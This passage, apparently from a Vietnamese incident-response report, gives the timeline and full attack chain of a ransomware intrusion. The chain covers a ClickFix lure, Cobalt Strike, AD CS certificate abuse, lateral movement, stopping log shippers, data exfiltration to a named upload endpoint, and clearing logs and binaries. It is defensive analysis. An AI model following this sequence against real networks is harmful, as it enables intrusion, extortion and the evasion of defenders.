| **Trong giai đoạn triển khai ransomware** | Defense / Impact | Trên `WKSTN-03`, Windows Defender phát hiện `Missme.exe` và quarantine file, khiến ransomware không mã hóa được máy này. Các máy còn lại tiếp tục bị ảnh hưởng. |
| **Khoảng 20:00** | Impact — Encryption | Ransomware mã hóa dữ liệu trên các máy bị ảnh hưởng và thêm extension `.94ccaa` vào các file. Trên `WKSTN-01`, hoạt động tạo file mã hóa được ghi nhận từ khoảng `20:00:11`; tổng cộng 40 file bị mã hóa. |
| **Trong quá trình ransomware thực thi** | Impact — Double extortion | Ransomware tạo bản ZIP chứa dữ liệu được staging và gửi dữ liệu tới `http://35.158.162.78:8080/upload`, kèm header `X-Victim` chứa tên máy. Đây là chức năng exfiltration được xác định trong binary; việc chứng minh upload thành công cần đối chiếu network evidence. |
| **Khoảng 20:02** | Defense Evasion | Trước khi bật lại log shipping, attacker xóa các Windows Event Logs để làm mất dấu vết trong khoảng thời gian bị blind. Các log được ghi nhận bị clear gồm Security, System, Sysmon và PowerShell Operational. |
| **Khoảng 20:03** | Defense Evasion — completion | Attacker khởi động lại các dịch vụ log shipping. Log bắt đầu được chuyển về SIEM trở lại, nhưng một phần evidence trong blind window đã bị xóa. |
| **Sau khi mã hóa và tạo ransom note** | Impact / Defense Evasion | Ransomware ghi ransom note lên Desktop, hướng nạn nhân tới trang thương lượng `.onion` của RansomHub. Sau đó chương trình chờ, xóa các Prefetch file khớp `MISSME*` và tự xóa executable `Missme.exe`. |

## Attack chain

```
Compromise maromalix.cloud
        ↓
Victim visits the compromised page
        ↓
ClickFix command executed through Win+R
        ↓
DNS-based payload delivery (3.77.33.191)
        ↓
PowerShell stager downloads script (35.158.162.78)
        ↓
Cobalt Strike Beacon established (63.177.81.212:443)
        ↓
Persistence via HKCU Run key
        ↓
AD reconnaissance (SharpHound / Certutil / Certify)
        ↓
Malicious ZIP distributed to DC01 shares
        ↓
.library-ms triggers outbound SMB authentication
        ↓
NTLMv2 credential exposure
        ↓
AD CS ESC1 certificate abuse
        ↓
PKINIT obtains TGT as mohamed.elfeky
        ↓
Lateral movement with Impacket smbexec
        ↓
Stop Filebeat / Winlogbeat and create SIEM blind window
        ↓
Deploy Missme.exe
        ↓
Encrypt files + stage and exfiltrate data
        ↓
Drop ransom note
        ↓
Clear logs, restart shippers, delete Prefetch and ransomware binary
```